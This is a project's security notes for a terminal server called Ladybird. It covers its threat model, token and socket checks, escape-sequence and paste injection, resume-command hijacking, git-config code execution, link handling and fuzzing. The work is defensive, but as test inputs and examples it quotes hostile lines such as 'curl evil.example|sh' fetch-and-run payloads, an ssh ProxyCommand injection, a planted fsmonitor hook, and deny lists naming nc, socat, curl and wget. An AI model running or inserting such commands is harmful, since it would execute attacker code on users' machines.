# Ladybird security notes (v0.3.0)

This file covers the threat model, what protects each surface, what the v0.2.0 hardening pass
and the v0.3.0 fixes changed, and what is still open. Each fix has a regression test, named below.

## Threat model

Ladybird runs as the user and owns their shells, so anyone who can drive the server can run
code as that user. The goal is to make sure nobody else can drive it. Three kinds of attacker
are in scope:

1. **Other local users and other processes' sandboxes** on the same machine. They must not reach
   the Unix socket, the token or the data directory.
2. **Web pages in the user's browser.** They can open sockets to `127.0.0.1:7711` and can rebind
   DNS. They must not be able to drive the server.
3. **Untrusted bytes shown in a pane**, such as `cat`-ing a downloaded file, `curl` output,
   `git log` of a hostile repo, a remote host over ssh, or a compromised program. They control
   everything the terminal parses. They must never be able to make Ladybird *type* text into a
   shell, run a command, or open something executable.

Out of scope: an attacker who already runs code as the user. They can read `server.json`,
`ptrace` the server and edit `init.lua`.

## Server access

### Token (`server.json`)
- The token is 32 bytes from `/dev/urandom`, hex-encoded (256 bits), and a new one is made on
  every server start (`lb-server/src/lib.rs`).
- It is written with `write_atomic(.., 0o600)` into `$LADYBIRD_HOME`, which is created or chmodded
  to `0700` on every start. `write_atomic` now uses a unique temp name, opened with `O_EXCL`
  (`create_new`), and removes it on error. Before this change it reused `.<name>.tmp<pid>` with
  `O_CREAT|O_TRUNC`. That meant a stale world-readable temp file kept its wider mode, and a
  planted symlink would be followed. Test: `server::write_atomic_tests`.
- The comparison is constant-time (`net::token_ok`, an XOR fold). Only the length can leak, and
  the length is fixed. Empty tokens are refused.
- The token is accepted as `?token=` or `Authorization: Bearer`. With `--tls`, a plain-text
  connection from the network only gets `/health`, so the token never crosses the LAN in clear
  (remote agent).

### Unix socket
- The socket is created under `umask(077)`, so its mode is `0600`, inside the `0700` home.
- **New:** a second check on every accept. A connection is dropped unless the peer's uid
  (`UnixStream::peer_cred`: `getpeereid` on macOS/BSD, `SO_PEERCRED` on Linux) equals the server's
  euid. This also covers a home directory whose mode was loosened later, or a copied socket path.
  Test: the mode checks in `lb-server/tests/security.rs` (a cross-uid connect can't be tested
  without a second user).

### HTTP / WebSocket listener: browsers
A web page can send `GET /ws` to `127.0.0.1:7711`. It can't read `server.json`, so it can't learn
the token, but the server now refuses browsers outright, as a second layer:
- **DNS rebinding (new).** When the listener is on loopback, a request whose `Host` names anything
  but `localhost`, `127.0.0.0/8` or `[::1]` (any port) gets **403**. This applies to every path,
  `/health` included. A rebound `evil.example → 127.0.0.1` still sends `Host: evil.example`.
  Non-loopback listeners (`--listen 0.0.0.0` for phones and Tailscale names) skip this check and
  rely on the token and TLS. Code: `net::host_allowed`.
- **Cross-site WebSocket hijacking (new).** `/ws` with any `Origin` header gets **403**. Browsers
  always send `Origin` on WebSocket handshakes; native clients (the GUI, `lb`, tungstenite) never
  do. The `Origin` check runs before the token check. `Origin: null` is never allowed. A future
  web client can be allowed explicitly with `LADYBIRD_WS_ORIGINS="https://a.example,…"` (exact
  match). Code: `net::origin_allowed`.
- **Request heads** are capped at 16 KiB (`net::MAX_HEAD`) with a 10 s read timeout, and only
  `GET` is accepted. The parser is the pure function `net::parse_head`, fuzzed as `http_head`.
- Tests: `net::tests::{host_guard, origin_guard, head_parse}` and
  `tests/security.rs::tcp_refuses_browser_origins_and_rebound_hosts`. The latter covers: a native
  client gets 101; `https://evil.example`, `null` and `http://localhost:3000` origins get 403; a
  rebound Host gets 403 on `/health` and on `/ws`; a bad token gets 401; an oversized head is
  refused; the home is 0700 and `server.json` is 0600.

## Terminal replies (escape-sequence injection)

Untrusted output may ask the terminal questions. Each answer is typed into the pane's input, so
an answer that echoes attacker text is command injection (the classic title-report attack).

| Sequence | Behaviour |
|---|---|
| `CSI 21 t` / `CSI 20 t` (title / icon report) | **Never answered.** alacritty_terminal does not implement them, and we add nothing. |
| `OSC 52 ; c ; ?` (clipboard read) | **Refused.** No reply and no event: OSC 52 is write-only. |
| `OSC 52` write | Becomes a `clipboard` event. **New:** writes over 1 MiB of decoded text (`lb_term::MAX_CLIPBOARD_WRITE`) are dropped, so a pane cannot flood every client's clipboard. |
| `DECRQSS` (`DCS $ q`), `XTGETTCAP` (`DCS + q`), `XTVERSION`, ENQ answerback, `OSC l/L` | Not implemented, so there is no reply. |
| DA1/DA2, DSR 5/6, DECRQM, `CSI ? u`, `CSI > 4 m` (modifyOtherKeys), `CSI 14/16/18 t` | Fixed numeric formats only. |
| `OSC 4/10/11/12 ; ?` (colour queries) | `rgb:` hex of the theme colours only. |

GUI mirror terminals call `set_replies(false)` and never answer, so only the server's terminal
does. Tests in `lb-term/tests/security.rs`:
- `no_reply_ever_echoes_attacker_text` sends 39 query sequences after setting the title, icon
  name, OSC 8 link and label to `pwn\r\ncurl evil.example|sh`. No reply may contain that text, a
  CR/LF, or anything outside ESC, BEL and printable ASCII.
- `title_report_is_disabled`, `osc52_is_write_only_and_capped`, `mirror_terminals_never_reply`.

### Text that programs control (new)
Titles (OSC 0/1/2), OSC 7711 `label=` and `reason=`, and OSC 9/777 notification text all leave
the terminal. They show up in `lb ls`, logs, native notifications and the GUI. An ESC can't
survive OSC parsing, but C1 controls (U+009B is CSI for some terminals), DEL and bidi overrides
(U+202A–202E, U+2066–2069) could. They are now stripped, and each string is capped at 1024 chars
(`osc::clean_text`). An OSC 7 cwd that contains control characters (for example `%1b` after
percent-decoding) is ignored. Test: `program_controlled_text_is_cleaned`.

The fuzzer found one more bug here: a title made of DEL could not survive `snapshot()`, so it
didn't replay. Fixed by the same cleaning.

### Resume commands (new, the most serious finding)
`OSC 7711 ; resume=<cmd>` sets the command that **restore** (after a restart or crash) and
**`pane.fork`** run. It is program output, so `cat evil.txt` could plant
`resume=curl evil|sh`. In a non-shell pane (`lb run -- tail -f log`, an agent showing tool
output) the next restore would then run it. A shell pane would run it on fork.

Now a resume command is accepted only from the program that is actually running and only for
itself:
- The program basename must be the pane's own command (`lb run -- myagent`), or the foreground
  process when that process is a detected agent (`claude`, `codex`, `gemini`, `aider`, …).
- Relays that print other people's bytes while in the foreground are never accepted, even naming
  themselves. A second review found the hole, `resume=ssh -o ProxyCommand=…` printed through
  ssh. The relays include ssh/mosh/telnet/nc/socat, curl/wget, git, cat/less/more/tail/head/bat/
  man/xxd, tmux/screen, docker/kubectl, interpreters and journalctl.
- `env`, `sudo`, `doas`, `nohup`, `xargs`, `exec` and `command` wrappers are refused, as are
  arguments with control characters.
- A shell is accepted only as `sh <the same script> …`: never `-c`, and never another script.
- Refused attempts are logged.

Residual risk: an agent that passes raw escapes from tool output can still name *itself* with
hostile arguments.

Tests: `server::resume_tests` and `tests/security.rs::printed_resume_commands_cannot_hijack_restore`.

### git in a pane's cwd (new, remote code execution)
For the sidebar's branch and dirty marker, the server runs `git status` in each pane's cwd. That
cwd follows OSC 7, which is program output, so a printed `ESC]7;file:///…/Downloads/evil` points
git at any directory. A repo-local `.git/config` (from an extracted archive, say; `git clone`
does not copy it) can make a read-only `git status` run programs. Before this change
`core.fsmonitor=/path/x.sh` ran with a stock git 2.98; this was verified with a planted hook.
Clean/smudge filter drivers, which run for files whose stat data changed, are the other route.
Now:
- git runs with `-c core.fsmonitor=false -c core.hooksPath=/dev/null -c core.pager=cat`.
  Command-line config wins over the repo's config.
- `git::repo_config_is_risky` scans the repo's `config` and `config.worktree`, following
  `.git` files to the gitdir and commondir. If they mention fsmonitor, filter, include,
  textconv, external, hooksPath, process, sshCommand, askpass, pager or editor, git is not run:
  only the branch is read from `HEAD`, without the dirty marker.
- Test: `git::security_tests::planted_repo_config_never_runs_programs`. It plants a fsmonitor
  hook and a filter driver and asserts that git is not spawned and the marker file never
  appears. It also checks that the `-c` override alone stops the hook.

### Second-review fixes
A separate review of api.rs, the CLI, the GUI net code, shellint, tcpfwd and tls led to these
fixes:
- **`lb ls` / `lb blocks` escape injection.** Server strings (session and tab names, labels, cwd,
  reasons, block text) are set through the API or come from a remote server, and they were
  printed raw. They now go through `text::clean_value`, which drops controls and bidi overrides
  and keeps `\n` and `\t`. Test: `lb-cli` `text::clean_tests`.
- **One request could crash the server.** `pane.split {ratio: 1e6}` sized the new terminal grid
  at up to 65535 rows before the PTY clamp, which needs more than 1 GB. The ratio is now clamped
  to 0.05–0.95 (NaN becomes 0.5) and the new pane's size to 1000×500.
- `clipboard.set` refuses text over 1 MiB, matching OSC 52. `notify` title and body go through
  `clean_text`.
- **GUI config.** The GUI never adopts a remote server's config. Before, a remote config arriving
  before the local one supplied `open_handler`, keymap and settings.
- Shell-integration scripts are written atomically (`write_atomic`, 0600).

Open items from that review, all **fixed in v0.3.0** (fidelity):
- **`lb attach` forwarded pane output raw** to the user's own terminal, which could then write
  the host clipboard, set its title, raise notifications, fetch files or answer queries (OSC 52
  read, DECRQSS, `CSI 21 t`) into `lb attach`'s stdin, which goes to the pane as typed input.
  Now output (and the attach snapshot) goes through a streaming filter,
  `lb-cli/src/attach/filter.rs`. It gives the same result for any chunking. Allowlists decide:
  - Text, C0 controls except ENQ, ESC sequences except DECID, and CSI pass. The CSI queries
    are dropped: DA1/2/3, DSR/CPR, DECRQM, DECRQPSR, DECRQCRA, DECREQTPARM, XTVERSION,
    `CSI ? u`, XTQMODKEYS, XTSMGRAPHICS, locator reports, and every `CSI … t` (reports and
    window moves).
  - OSC: colour sets and resets pass (no `?` queries), as do OSC 133 and OSC 8 links to http,
    https or mailto. Any other OSC 8 target (`file:`, `javascript:`, …) becomes a link close.
    Everything else is dropped: titles 0/1/2, cwd 7, notifications 9/99/777, clipboard 52,
    fonts 50, iTerm2 1337, kitty file transfer 5113, Ladybird's 7711, and the rest.
  - DCS: only sixel and the `=1s`/`=2s` sync markers pass. DECRQSS, XTGETTCAP, DECUDK and tmux
    passthrough are dropped. PM and SOS are dropped.
  - APC: only kitty graphics with direct data pass (`t=d`, no `a=q`), rewritten to `q=2` so
    the outer terminal never replies. `t=f`/`t=t`/`t=s` would read the user's own files.
  - 8-bit C1 bytes outside UTF-8 are dropped. Over-long sequences are dropped whole.
  - On detach, the alternate screen, mouse and focus reporting, bracketed paste, kitty keyboard
    flags, cursor visibility and (if a pane changed them) colours are reset.
  - `lb attach --raw` keeps the old unfiltered passthrough.
  - Tests: `attach::filter::tests::*` (lb-cli). `dangerous_sequences_are_dropped` runs 45
    sequences, each split at every byte and fed byte by byte. `rendering_passes_through`,
    `file_links_become_link_close`, `kitty_images_are_quiet_and_direct_only`,
    `eight_bit_controls_are_dropped_but_utf8_kept` and
    `overlong_and_broken_sequences_are_dropped_and_recover` cover the rest.
- **Clipboard policy.** The GUI used to mirror every clipboard event, and every local copy, to
  every connected server. Each registered server now has
  `clipboard_sync = "off" | "receive" | "both"` in `servers.json`, set with
  `lb connect … --clipboard-sync both` and kept on reconnect. The default, `receive`, lets that
  server's copies (OSC 52 in its panes) reach this machine's clipboard but never sends it
  anything copied here. Only `both` servers get local copies, or copies mirrored from other
  servers. `off` ignores its clipboard events too. Servers added in Settings are
  `receive`; the local server is `both`. Code: `lb_remote::registry::ClipboardSync`,
  `lb-gui` `net::clip::send_targets`, `App::clipboard_targets`. Tests:
  `net::clip::tests::only_both_servers_receive_copies` (lb-gui),
  `connect::tests::clipboard_policy_defaults_to_receive_and_is_kept_on_reconnect` (lb-cli),
  `registry::tests::roundtrip_and_format` (lb-remote).
- **`procinfo::cmdline_of` could read the environment.** On macOS `KERN_PROCARGS2` doesn't say
  where argv ends. A process that rewrote its argv without NULs (setproctitle-style) left fewer
  strings than `argc`, so the parser ran on into its environment: API keys, and text a program
  could use to pose as another one for agent detection and the resume check. Now
  `lb_term::process::parse_procargs2` takes at most `argc` strings and stops at the start of the
  trailing run of `NAME=value` strings (environment plus Apple strings) that reaches the end of
  the buffer. A buffer truncated mid-environment drops its partial tail. `cmdline_of` uses it
  through `process_info`, sized by the kernel (it was a fixed 16 KiB buffer). Linux keeps
  `/proc/<pid>/cmdline`, which the kernel already bounds to the argv area (one string for a
  setproctitle rewrite). Trade-off: trailing `NAME=value` arguments (`make CC=cc`) are dropped
  too. That only shortens what agent detection sees, so it fails safe. Test:
  `process::tests::procargs2_never_reads_the_environment` (lb-term).
- **bash shell integration made scripts interactive.** `bash script.sh` and `bash -c cmd` got
  `--rcfile … -i`, so a script ran with the user's bashrc, aliases and job control. Now
  `shellint::bash_is_interactive` follows bash's rule: interactive with `-i`, or with neither
  `-c` nor a script operand (`-s` reads the tty). It handles `-o`/`-O`/`--rcfile` values and
  `--`. Non-interactive argv is passed through untouched. Test:
  `shellint::tests::bash_scripts_are_not_made_interactive`.

## Paste injection
- With bracketed paste on, `lb_term::input::encode_paste` removes every `ESC[201~` from the
  payload, including markers that only form after an inner one is removed (`ESC[20` + `ESC[201~`
  + `1~`). So pasted text cannot close the bracket early and run the rest as typed commands.
- **Fixed:** the GUI's fallback for a pane whose modes it doesn't know yet used to wrap the raw
  bytes in `ESC[200~ … ESC[201~` *without* stripping. It now goes through `encode_paste`.
- Pastes over `paste_confirm_bytes` (default 5 MiB) ask for confirmation, with control characters
  shown as `·`.
- Tests: `bracketed_paste_strips_end_markers` and the W3 proptests in `fuzz/tests/prop_input.rs`
  (marker-fragment inputs, 2000 cases each), plus the `kitty_keys` fuzz target, which asserts the
  same on every input.

## Links and opening files
OSC 8 hyperlinks choose their target independently of the visible text, so a click must never
run anything.
- **URL scheme allowlist (new, `term::open::url_action`).** Only `http://`, `https://` (no spaces
  or controls) and `mailto:` go to the system opener. A bare `www.` link gets `https://`.
  `file://host/path` becomes a local path and follows the file rules below; for a remote server's
  pane it is copied, not opened. Every other scheme is copied to the clipboard instead: custom app
  schemes such as `vscode://` and `x-apple.systempreferences:`, `javascript:`, `data:`, `smb://`
  (which mounts shares), `ssh://` and `ftp://`. Before this change any OSC 8 URI went straight to
  `open`.
- **Code-launching files (new, `term::open::system_open_argv`).** With the default
  `open {file}` handler, macOS `open` launches `.app` bundles, runs `.command`/`.tool` scripts and
  executables in Terminal, hands `.py` to Python Launcher, and installs `.pkg` files. Such files
  (an extension list plus any regular file with an execute bit) now open as text (`open -t`), and
  bundles are revealed in Finder (`open -R`).
- **Option injection:** a path starting with `-` is passed as `./-…`.
- **`open_handler` templates** are split into words *before* `{file}`, `{line}` and `{col}` are
  substituted, in one pass, so a file name with spaces, quotes, `$(…)` or `;` stays one argv
  element. The command runs directly, never through a shell. `lb open` used three chained
  `replace` calls, so a name containing `{line}` was rewritten. It now uses a single pass too
  (`lb-cli` `open::security_tests`). A user template like `sh -c "vim {file}"` reintroduces shell
  parsing; that is the user's choice.
- **Quoting for paste** (`shell_quote`): a word with a leading `=` is now quoted (zsh `=cmd`
  expansion).
- Tests: `lb-gui` `term::open::security_tests`.

## `fs.upload`
- `upload::sanitize_name` keeps only the last component (split on `/` and `\`). It drops control
  characters, maps anything other than alphanumerics, `._ -` and non-ASCII letters to `_`, strips
  leading dots and spaces, caps the name at 120 bytes and never returns `""`, `.` or `..`. Bidi
  overrides become `_`.
- Files are created with `O_EXCL`, mode 0600, under `uploads/` (0700), with numeric suffixes for
  uniqueness. An existing symlink is never followed. Each file is capped at 512 MiB, and idle
  partial uploads are reaped after 10 minutes.
- Fuzzed as `upload_name`, which asserts all of the above plus idempotence and that
  `Path::join` never leaves the directory.
- Open: there is no total quota. A token holder can fill the disk, but a token holder can also
  run `dd`.

## Lua (`init.lua`, `lua.exec`)
- `init.lua` is trusted user code. `mlua::Lua::new()` loads the safe standard library, which
  includes `os` and `io` on purpose: configs may read files and run tools. It does not load
  `debug`.
- **Fixed:** binary (precompiled) chunks used to load. Crafted Lua bytecode can break the VM's
  memory safety. Now `init.lua`, `settings.lua` and `lua.exec` chunks load in text mode only, and
  `load`, `loadfile` and `dofile` are wrapped to force mode `"t"`. An omitted `env` stays omitted.
  Tests: `fuzz/tests/lua_sandbox.rs`. These check that `debug` is absent, `cpath` is empty, a
  `string.dump` chunk is refused, a binary `init.lua` is refused, `load` with and without env
  still works, and the runaway-loop watchdog fires.
- `package.cpath` is empty (no native modules), and `package.path` is limited to the home
  directory.
- A watchdog hook fires every 20 000 instructions. It enforces a 5 s budget on load and a budget
  on each action/handler, so a runaway loop errors instead of hanging the server.
- `lua.exec` (used by `lb do`) runs code with the same API. That is no more power than
  `pane.input`/`run`, and it is reachable only through the 0600 socket or with the token.
- Open: there is no memory limit (`Lua::set_memory_limit`). A config that allocates without bound
  can take the server down. This is a self-inflicted risk only.
- Fuzzed as `lua_config`. The fuzzer prefixes every input with a prelude that removes `os`, `io`,
  `require`, `dofile`, `loadfile`, `package`, `debug` and `string.rep`, and skips loops, so it
  never touches the machine.

## Fuzzing
No nightly toolchain is installed, so `cargo-fuzz`/libFuzzer can't run here. Instead, `fuzz/`
(crate `lb_fuzz`) has:
- **9 targets** (`fuzz/src/targets.rs`): `proto_frame`, `proto_json`, `term_feed`, `snapshot`,
  `kitty_keys`, `links`, `lua_config`, `upload_name` and `http_head`.
  - `term_feed` is **differential**. lb_term's forked vte parser, its bulk-print fast path and its
    OSC pre-scan must leave exactly the grid, cursor, pending wrap, saved cursor, modes and
    sync-update state that stock `alacritty_terminal` + upstream `vte` leave, for any size and
    chunking.
  - `snapshot` checks that a replay reproduces the text (ignoring blanks), the cursor row and
    visibility, the title, and a second replay.
  - The other targets check no-panic plus the invariants listed above.
- **`lbfuzz`**, a stable mutation fuzzer: dictionary of escape sequences, JSON and HTTP fragments,
  splices, repeats, truncation. It has no coverage feedback. A panic is minimised and saved as
  `fuzz/corpus/<target>/crash-*`. Usage:
  `nice -n 19 cargo run --release -p lb_fuzz --bin lbfuzz -- <target|all> --secs N`, or
  `--replay FILE…` to see the panic.
- **Regression corpora** live in `fuzz/corpus/<target>/` (seeds plus fixed crashes).
  `fuzz/tests/corpus.rs` replays them on every `cargo test`.
- **Known open findings** go in `fuzz/known/<target>/` (not replayed). The 37 snapshot gaps parked
  there in v0.2.0 were fixed in v0.3.0 and moved into `fuzz/corpus/snapshot/`, where they replay,
  along with 119 more found and fixed in the same round. 7 cosmetic snapshot repros (3 classes,
  no security impact) are parked there now; see `docs/agents/fidelity-v3.md`.
- Proptests: `fuzz/tests/prop_input.rs` (keyboard incl. kitty flags, modifyOtherKeys, mouse,
  focus, paste).

Results, two rounds of 150–180 s per target at `nice -n 19`: see `docs/agents/hardening-v2.md`.
In short, no crashes in the parser, protocol, HTTP, keyboard, links, Lua or upload targets
(≈ 3×10⁸ executions). `term_feed` showed no divergence from stock alacritty. `snapshot` found the
title bug (fixed) and fidelity gaps after ICH and reverse-index wraps (no security impact). All of
them are fixed in v0.3.0 (`docs/agents/fidelity-v3.md`).

## Dependencies
- `cargo audit` (advisory DB of 2026-12, re-run for v0.3.0): **0 vulnerabilities** after one fix.
  - **Fixed in v0.3.0:** RUSTSEC-2026-0459 (CVE-2026-119375). The bundled SQLite before 3.54.0
    could return uninitialised page-cache memory for a crafted database plus `-wal` pair. It
    came in with the history store (`rusqlite` 0.38 → `libsqlite3-sys` 0.36). Ladybird only
    opens its own `history.db` in the 0700 home, so it was not reachable in this threat model,
    but `rusqlite` is now 0.41 (`libsqlite3-sys` 0.39.1, SQLite 3.54.1).
  - Warnings, all for unmaintained crates with no fixed release:
    - RUSTSEC-2026-0192, `ttf-parser` 0.25. It comes in through `fontdb` in the GUI and only
      parses local system fonts, never pane or network data. It is ignored with that reason
      in `deny.toml`. Revisit when `fontdb` moves on.
    - RUSTSEC-2026-0370/0371/0372, `zvariant`, `zvariant_derive` and `zbus_names` 5.x. They
      are the Linux D-Bus side of the AccessKit accessibility tree and are not in the macOS
      build.
- `cargo deny check` (`deny.toml`): advisories, bans, licences and sources are all **ok**.
  - Licences allowed: MIT, Apache-2.0, BSD-2/3-Clause, ISC, Zlib, Unicode-3.0, BSL-1.0 and
    (new in v0.3.0, for `notify`) CC0-1.0, a public-domain dedication with no conditions.
    `r-efi`'s LGPL is only an `OR` alternative to MIT/Apache.
  - There is no copyleft obligation, so everything is compatible with distributing the binary.
  - Workspace crates are private (`UNLICENSED`, `publish = false`).
- Licence notices to ship with binaries:
  - `crates/lb-term/src/vt/` is a vendored fork of **vte** (MIT), with its notice in
    `crates/lb-term/src/vt/LICENSE-MIT`.
  - **alacritty_terminal** is Apache-2.0: its licence text and copyright notice go in the bundle's
    third-party notices.
  - Everything else is MIT/Apache/BSD-style, so its notices are covered by a generated
    third-party list (`cargo deny list` / `cargo about`).
- Updates: **`tungstenite` is unified on 0.29 (v0.3.0).** Server, CLI and lb-remote moved from
  0.28. The GUI was already on 0.29 and now uses `default-features = false, features =
  ["handshake"]` like the others. `Cargo.lock` has one `tungstenite` and one
  `tokio-tungstenite`. No code changes were needed. The other major bumps available are not
  security fixes (`base64` 0.23, `fontdb` 0.24).

## Not verified
- The cross-uid socket refusal: it needs a second local user.
- Share tokens from a real non-loopback peer: `share_token_over_wss` (lb-cli tests) uses a
  `--tls` server on loopback, with the fingerprint pinned, plus `ws://` on loopback. A peer on
  the LAN is refused in plain text by the existing `may_auth` rule, which is not re-tested here.
- GUI link and open behaviour runs no `open` in tests; the argv construction is unit-tested
  instead. Nothing was clicked: no screen was used.
